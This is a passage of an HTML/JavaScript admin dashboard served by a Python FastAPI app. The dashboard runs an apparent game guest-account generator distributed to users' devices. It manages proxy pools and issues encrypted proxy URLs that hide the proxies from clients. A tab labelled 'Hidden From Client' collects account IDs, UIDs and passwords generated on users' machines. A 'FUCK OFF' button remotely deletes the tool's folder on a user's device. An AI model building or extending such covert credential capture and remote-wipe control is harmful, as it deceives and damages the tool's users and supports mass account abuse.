    <!-- TAB 1: APPROVED DEVICES -->
    <div id="tabDevices" class="panel active">
      <div class="card">
        <h2>Approved Permanent Devices (One-Time Confirmed)</h2>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>User Name</th>
                <th>Device Model & OS</th>
                <th>Permanent Device ID</th>
                <th>Using API</th>
                <th>IP & Last Active</th>
                <th>Controls</th>
              </tr>
            </thead>
            <tbody id="approvedTable"></tbody>
          </table>
        </div>
      </div>
    </div>

    <!-- TAB 2: USER MENU (PENDING) -->
    <div id="tabUserMenu" class="panel">
      <div class="card">
        <h2>User Menu — Waiting For Confirmation (Auto-Clears in 15m if Ignored)</h2>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Set User Name</th>
                <th>Device Model & OS</th>
                <th>Permanent Device ID</th>
                <th>IP Address</th>
                <th>Detected At</th>
                <th>Actions</th>
              </tr>
            </thead>
            <tbody id="pendingTable"></tbody>
          </table>
        </div>
      </div>
    </div>

    <!-- TAB 3: BANNED / UNBAN / WIPED -->
    <div id="tabBanned" class="panel">
      <div class="card">
        <h2>Banned & Wiped Devices (Unban to Restore Access)</h2>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Name</th>
                <th>Device Model</th>
                <th>Permanent Device ID</th>
                <th>Status</th>
                <th>IP Address</th>
                <th>Controls</th>
              </tr>
            </thead>
            <tbody id="bannedTable"></tbody>
          </table>
        </div>
      </div>
    </div>

    <!-- TAB 4: PROXY API GENERATOR -->
    <div id="tabApi" class="panel">
      <div class="card">
        <h2>Generate Encrypted Per-User Proxy API URL</h2>
        <div class="flex-row" style="margin-bottom:10px;">
          <input type="text" id="apiLabelInput" placeholder="কার জন্য API? নাম লেখো (যেমন: User 1 - Zahir)" style="max-width:340px;">
          <input type="number" id="apiCountInput" value="300" min="1" max="50000" style="max-width:160px;">
          <button class="btn btn-primary" style="padding:11px 18px;" onclick="createApiUrl()">+ Generate Unique API URL</button>
        </div>
        <p style="color:var(--text-dim); font-size:12px;">এই URL ব্রাউজারে খুললে প্রক্সি দেখা যাবে না—শুধুমাত্র AgsGuestGenV3.py RAM-এ ডিক্রিপ্ট করে চালাতে পারবে।</p>
      </div>

      <div class="card">
        <h2>Generated Proxy APIs & Live Device Usage</h2>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Owner Name</th>
                <th>Unique Protected API URL</th>
                <th>Proxies</th>
                <th>Devices Used</th>
                <th>Status</th>
                <th>Controls</th>
              </tr>
            </thead>
            <tbody id="apiTable"></tbody>
          </table>
        </div>
      </div>
    </div>

    <!-- TAB 5: LOAD PROXY -->
    <div id="tabLoad" class="panel">
      <div class="card">
        <h2>Load Raw Proxies (Paste Box)</h2>
        <textarea id="proxyPasteArea" rows="10" placeholder="socks5://208.102.51.6:58208&#10;192.168.1.1:8080:user:pass&#10;..."></textarea>
        <div class="flex-row" style="margin-top:14px;">
          <button class="btn btn-primary" style="padding:11px 18px;" onclick="loadProxies()">Load Proxies Into Pool</button>
          <button class="btn btn-ghost" style="padding:11px 18px;" onclick="clearFreeProxies()">Clear Unused Pool</button>
          <span id="loadMsg" style="color:#34d399; font-size:13px;"></span>
        </div>
      </div>
    </div>

    <!-- TAB: ULTRA RARE CAPTURE -->
    <div id="tabRareCapture" class="panel">
      <div class="card">
        <h2>Ultra Rare Capture (6-10 Same Digits — Hidden From Client)</h2>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Time</th>
                <th>Account ID</th>
                <th>UID</th>
                <th>Password</th>
                <th>Region</th>
                <th>Why Rare</th>
                <th>User / Device</th>
              </tr>
            </thead>
            <tbody id="rareCapTable"></tbody>
          </table>
        </div>
      </div>
    </div>

    <!-- TAB 6: SCAMMER ALERTS -->
    <div id="tabAlerts" class="panel">
      <div class="card">
        <div class="flex-row" style="justify-content:space-between; margin-bottom:14px;">
          <h2 style="margin:0;">Scammer & File-Edit Detection Logs</h2>
          <button class="btn btn-ghost" onclick="clearAlerts()">Clear Logs</button>
        </div>
        <div class="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Time</th>
                <th>OS Username</th>
                <th>Device Model</th>
                <th>Device ID</th>
                <th>IP</th>
                <th>Violation Reason</th>
              </tr>
            </thead>
            <tbody id="alertTable"></tbody>
          </table>
        </div>
      </div>
    </div>
  </div>
</div>

<script>
let adminPass = localStorage.getItem("ags_admin_pass_v3") || "";

async function apiReq(url, method="GET", body=null) {
  const opts = { method, headers: { "X-Admin-Pass": adminPass, "Content-Type": "application/json" } };
  if (body) opts.body = JSON.stringify(body);
  const res = await fetch(url, opts);
  if (res.status === 401) { logout(); throw new Error("Unauthorized"); }
  return res;
}

async function doLogin() {
  const p = document.getElementById("passInput").value.trim();
  const errEl = document.getElementById("loginErr");
  const btn = document.getElementById("unlockBtn");
  errEl.innerText = "";
  if (!p) { errEl.innerText = "পাসওয়ার্ড লেখো!"; return; }
  btn.innerText = "CHECKING...";
  try {
    const res = await fetch("/admin/login", {
      method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ password: p })
    });
    if (res.ok) {
      adminPass = p;
      localStorage.setItem("ags_admin_pass_v3", p);
      document.getElementById("loginView").style.display = "none";
      document.getElementById("appView").style.display = "block";
      refreshState();
    } else {
      errEl.innerText = "ভুল পাসওয়ার্ড!";
    }
  } catch (e) {
    errEl.innerText = "সার্ভার কানেকশন এরর!";
  } finally {
    btn.innerText = "UNLOCK DASHBOARD";
  }
}

function logout() {
  localStorage.removeItem("ags_admin_pass_v3");
  adminPass = "";
  document.getElementById("appView").style.display = "none";
  document.getElementById("loginView").style.display = "flex";
}

function switchTab(id, btn) {
  document.querySelectorAll(".panel").forEach(p => p.classList.remove("active"));
  document.querySelectorAll(".tab-btn").forEach(b => b.classList.remove("active"));
  document.getElementById(id).classList.add("active");
  btn.classList.add("active");
}

async function refreshState() {
  const res = await apiReq("/admin/state");
  const data = await res.json();

  document.getElementById("stFree").innerText = data.stats.free_proxies;
  document.getElementById("stAssigned").innerText = data.stats.assigned_proxies;
  document.getElementById("stApis").innerText = data.stats.total_apis;
  document.getElementById("stApproved").innerText = data.stats.approved_devices;
  document.getElementById("stPending").innerText = data.stats.pending_devices;
  document.getElementById("stBanned").innerText = data.stats.banned_devices;
  document.getElementById("pendingBadge").innerText = data.stats.pending_devices;
  document.getElementById("alertBadge").innerText = data.stats.scam_alerts;
  document.getElementById("rareCapBadge").innerText = data.stats.rare_captures || 0;

  // Approved Devices
  const appTb = document.getElementById("approvedTable");
  appTb.innerHTML = "";
  data.devices.filter(d => d.status === "APPROVED").forEach(d => {
    appTb.innerHTML += `<tr>
      <td><b style="color:#38bdf8;">${esc(d.custom_name)}</b><br><small style="color:var(--text-dim)">User: ${esc(d.os_user)}</small></td>
      <td>${esc(d.device_model)}<br><small style="color:var(--text-dim)">${esc(d.os_info)}</small></td>
      <td><code>${esc(d.device_id)}</code></td>
      <td><span class="pill pill-active">${esc(d.api_label)}</span></td>
      <td>${esc(d.ip_address)}<br><small style="color:var(--text-dim)">${esc(d.last_seen)}</small></td>
      <td class="flex-row">
        <button class="btn btn-ghost" onclick="renameDevice('${esc(d.device_id)}', '${esc(d.custom_name)}')">Name</button>
        <button class="btn btn-yellow" onclick="banDevice('${esc(d.device_id)}', '${esc(d.custom_name)}')">Ban</button>
        <button class="btn btn-fuckoff" onclick="fuckOffDevice('${esc(d.device_id)}', '${esc(d.custom_name)}')">FUCK OFF</button>
      </td>
    </tr>`;
  });

  // Pending Devices
  const penTb = document.getElementById("pendingTable");
  penTb.innerHTML = "";
  data.devices.filter(d => d.status === "PENDING").forEach(d => {
    const safeId = d.device_id.replace(/[^a-zA-Z0-9]/g, "_");
    penTb.innerHTML += `<tr>
      <td><input type="text" id="name_${safeId}" placeholder="ইউজারের নাম লেখো..." style="max-width:170px;"></td>
      <td><b>${esc(d.device_model)}</b><br><small style="color:var(--text-dim)">${esc(d.os_info)} | User: ${esc(d.os_user)}</small></td>
      <td><code>${esc(d.device_id)}</code></td>
      <td>${esc(d.ip_address)}</td>
      <td>${esc(d.first_seen)}</td>
      <td class="flex-row">
        <button class="btn btn-green" onclick="approveDevice('${esc(d.device_id)}', 'name_${safeId}')">✔ Confirm</button>
        <button class="btn btn-yellow" onclick="banDevice('${esc(d.device_id)}', 'Pending User')">Ban</button>
        <button class="btn btn-fuckoff" onclick="fuckOffDevice('${esc(d.device_id)}', 'Pending User')">FUCK OFF</button>
      </td>
    </tr>`;
  });

  // Banned / Wiped Devices
  const banTb = document.getElementById("bannedTable");
  banTb.innerHTML = "";
  data.devices.filter(d => d.status === "BANNED" || d.status === "WIPED").forEach(d => {
    const stBadge = d.status === "WIPED"
      ? `<span class="pill pill-ban">WIPED (FUCK OFF)</span>`
      : `<span class="pill pill-off">BANNED</span>`;
    banTb.innerHTML += `<tr>
      <td><b>${esc(d.custom_name)}</b></td>
      <td>${esc(d.device_model)}</td>
      <td><code>${esc(d.device_id)}</code></td>
      <td>${stBadge}</td>
      <td>${esc(d.ip_address)}</td>
      <td class="flex-row">
        <button class="btn btn-green" onclick="unbanDevice('${esc(d.device_id)}')">Unban</button>
        <button class="btn btn-fuckoff" onclick="fuckOffDevice('${esc(d.device_id)}', '${esc(d.custom_name)}')">FUCK OFF</button>
        <button class="btn btn-ghost" onclick="deleteDevice('${esc(d.device_id)}')">Delete</button>
      </td>
    </tr>`;
  });

  // APIs
  const apiTb = document.getElementById("apiTable");
  apiTb.innerHTML = "";
  data.apis.forEach(a => {
    const devListHtml = a.devices.length === 0
      ? `<span style="color:var(--text-dim)">0 devices</span>`
      : `<b>${a.device_count} Device(s):</b>` + a.devices.map(u => `<div class="dev-tag">${esc(u.device_model)}</div>`).join("");
    const stPill = a.status === "ACTIVE"
      ? `<span class="pill pill-active">ACTIVE</span>`
      : `<span class="pill pill-off">DISCONNECTED</span>`;
    apiTb.innerHTML += `<tr>
      <td><b>${esc(a.label)}</b></td>
      <td>
        <span class="url-box" title="${esc(a.url)}">${esc(a.url)}</span>
        <button class="btn btn-ghost" onclick="copyUrl('${esc(a.url)}')">Copy</button>
      </td>
      <td><b>${a.proxy_count}</b></td>
      <td>${devListHtml}</td>
      <td>${stPill}</td>
      <td class="flex-row">
        <button class="btn btn-ghost" onclick="renameApi(${a.id}, '${esc(a.label)}')">Name</button>
        <button class="btn btn-yellow" onclick="toggleApi(${a.id})">${a.status === "ACTIVE" ? "Disconnect" : "Connect"}</button>
        <button class="btn btn-fuckoff" onclick="deleteApi(${a.id})">Delete</button>
      </td>
    </tr>`;
  });

  // Ultra Rare Captures
  const rcTb = document.getElementById("rareCapTable");
  rcTb.innerHTML = "";
  (data.rare_captures || []).forEach(r => {
    rcTb.innerHTML += `<tr>
      <td>${esc(r.created_at)}</td>
      <td><b style="color:#f43f5e; font-size:14px;">${esc(r.account_id)}</b></td>
      <td><code>${esc(r.uid)}</code></td>
      <td><code style="color:#fbbf24;">${esc(r.password)}</code></td>
      <td><span class="pill pill-active">${esc(r.region)}</span></td>
      <td><span class="pill pill-ban">${esc(r.reason)}</span></td>
      <td>${esc(r.os_user)}<br><small style="color:var(--text-dim)">${esc(r.device_id)}</small></td>
    </tr>`;
  });

  // Scammer Alerts
  const alTb = document.getElementById("alertTable");
  alTb.innerHTML = "";
  data.alerts.forEach(al => {
    alTb.innerHTML += `<tr>
      <td>${esc(al.created_at)}</td>
      <td><b style="color:#fbbf24;">${esc(al.os_user)}</b></td>
      <td>${esc(al.device_model)}</td>
      <td><code>${esc(al.device_id)}</code></td>
      <td>${esc(al.ip_address)}</td>
      <td><span class="pill pill-ban">${esc(al.reason)}</span></td>
    </tr>`;
  });
}

async function loadProxies() {
  const txt = document.getElementById("proxyPasteArea").value;
  if (!txt.trim()) return;
  const res = await apiReq("/admin/proxies/load", "POST", { proxies: txt });
  const d = await res.json();
  document.getElementById("proxyPasteArea").value = "";
  document.getElementById("loadMsg").innerText = `✔ নতুন ${d.added} টি প্রক্সি লোড হয়েছে!`;
  refreshState();
}
async function clearFreeProxies() {
  if (!confirm("সব অব্যবহৃত (Free) প্রক্সি মুছে ফেলবে?")) return;
  await apiReq("/admin/proxies/clear-free", "POST");
  refreshState();
}
async function createApiUrl() {
  const label = document.getElementById("apiLabelInput").value.trim() || "User API";
  const count = parseInt(document.getElementById("apiCountInput").value) || 300;
  const res = await apiReq("/admin/api/create", "POST", { label, count });
  const d = await res.json();
  if (!res.ok) { alert(d.error || "Error creating API"); return; }
  document.getElementById("apiLabelInput").value = "";
  refreshState();
}
async function toggleApi(id) { await apiReq(`/admin/api/toggle/${id}`, "POST"); refreshState(); }
async function renameApi(id, oldName) {
  const n = prompt("নতুন নাম লেখো:", oldName);
  if (n && n.trim()) { await apiReq(`/admin/api/rename/${id}`, "POST", { label: n.trim() }); refreshState(); }
}
async function deleteApi(id) {
  if (!confirm("এই API URL এবং এর প্রক্সিগুলো ডিলিট করবে?")) return;
  await apiReq(`/admin/api/delete/${id}`, "DELETE");
  refreshState();
}
async function approveDevice(devId, inputId) {
  const nameVal = document.getElementById(inputId).value.trim() || "Approved User";
  await apiReq("/admin/device/action", "POST", { device_id: devId, action: "APPROVE", name: nameVal });
  refreshState();
}
async function unbanDevice(devId) {
  await apiReq("/admin/device/action", "POST", { device_id: devId, action: "UNBAN" });
  refreshState();
}
async function banDevice(devId, name) {
  if (!confirm(`"${name}" কে Ban করবে? (পরে চাইলে Unban করতে পারবে)`)) return;
  await apiReq("/admin/device/action", "POST", { device_id: devId, action: "BAN" });
  refreshState();
}
async function renameDevice(devId, oldName) {
  const n = prompt("ইউজারের নাম সেট করো:", oldName);
  if (n && n.trim()) { await apiReq("/admin/device/action", "POST", { device_id: devId, action: "RENAME", name: n.trim() }); refreshState(); }
}
async function fuckOffDevice(devId, name) {
  if (!confirm(`WARNING: "${name}" এর ডিভাইস থেকে পুরো ফোল্ডার ডিলিট করে দেবে?`)) return;
  await apiReq("/admin/device/action", "POST", { device_id: devId, action: "FUCK_OFF" });
  refreshState();
}
async function deleteDevice(devId) {
  await apiReq("/admin/device/action", "POST", { device_id: devId, action: "DELETE" });
  refreshState();
}
async function clearAlerts() {
  await apiReq("/admin/alerts/clear", "POST");
  refreshState();
}
function copyUrl(u) { navigator.clipboard.writeText(u); alert("Protected API URL Copied:\n" + u); }
function esc(s) { return String(s || "").replace(/[&<>"']/g, m => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[m])); }

if (adminPass) {
  apiReq("/admin/state").then(r => {
    if (r.ok) {
      document.getElementById("loginView").style.display = "none";
      document.getElementById("appView").style.display = "block";
      refreshState();
    }
  }).catch(() => {});
}
setInterval(() => { if (adminPass && document.getElementById("appView").style.display === "block") refreshState(); }, 8000);
</script>
</body>
</html>
"""

@app.get("/", response_class=HTMLResponse)
async def serve_dashboard():
    return DASHBOARD_HTML
